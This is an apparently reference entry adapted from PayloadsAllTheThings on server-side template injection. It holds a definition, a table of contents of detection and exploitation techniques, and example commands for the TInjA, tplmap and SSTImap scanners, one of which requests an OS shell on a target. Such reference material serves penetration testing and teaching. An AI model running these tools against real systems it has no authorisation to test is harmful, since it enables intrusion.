---
id: patt-server-side-template-injection
name: Server Side Template Injection
description: Template injection allows an attacker to include template code into an existing (or not) template. A template engine makes designing HTML pages easier by using 
tags: [web, payloadsallthethings, ssti]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Server Side Template Injection/README.md
---

# Server Side Template Injection

> Template injection allows an attacker to include template code into an existing (or not) template. A template engine makes designing HTML pages easier by using static template files which at runtime replaces variables/placeholders with actual values in the HTML pages.

## Summary

- [Tools](#tools)
- [Methodology](#methodology)
    - [Detection and Exploitation Techniques](#detection-and-exploitation-techniques)
        - [Rendered](#rendered)
        - [Error-Based](#error-based)
        - [Boolean-Based](#boolean-based)
        - [Time-Based](#time-based)
        - [Out of Bounds](#out-of-bounds)
        - [Polyglot-Based](#polyglot-based)
    - [Universal Detection Payloads](#universal-detection-payloads)
    - [Manual Detection and Exploitation](#manual-detection-and-exploitation)
        - [Identify the Vulnerable Input Field](#identify-the-vulnerable-input-field)
        - [Inject Template Syntax](#inject-template-syntax)
        - [Enumerate the Template Engine](#enumerate-the-template-engine)
        - [Escalate to Code Execution](#escalate-to-code-execution)
- [Labs](#labs)
- [References](#references)

## Tools

- [Hackmanit/TInjA](https://github.com/Hackmanit/TInjA) - An efficient SSTI + CSTI scanner which utilizes novel polyglots

  ```bash
  tinja url -u "http://example.com/?name=Kirlia" -H "Authentication: Bearer ey..."
  tinja url -u "http://example.com/" -d "username=Kirlia"  -c "PHPSESSID=ABC123..."
  ```

- [epinna/tplmap](https://github.com/epinna/tplmap) - Server-Side Template Injection and Code Injection Detection and Exploitation Tool

  ```powershell
  python2.7 ./tplmap.py -u 'http://www.target.com/page?name=John*' --os-shell
  python2.7 ./tplmap.py -u "http://192.168.56.101:3000/ti?user=*&comment=supercomment&link"
  python2.7 ./tplmap.py -u "http://192.168.56.101:3000/ti?user=InjectHere*&comment=A&link" --level 5 -e jade
  ```

- [vladko312/SSTImap](https://github.com/vladko312/SSTImap) - Automatic SSTI detection tool with interactive interface based on [epinna/tplmap](https://github.com/epinna/tplmap)

  ```bash
  python3 ./sstimap.py -u 'https://example.com/page?name=John' -s
  python3 ./sstimap.py -i -u 'https://example.com/page?name=Vulnerable*&message=My_message' -l 5 -e jade
  python3 ./sstimap.py -i -A -m POST -l 5 -H 'Authorization: Basic bG9naW46c2VjcmV0X3Bhc3N3b3Jk'
  ```
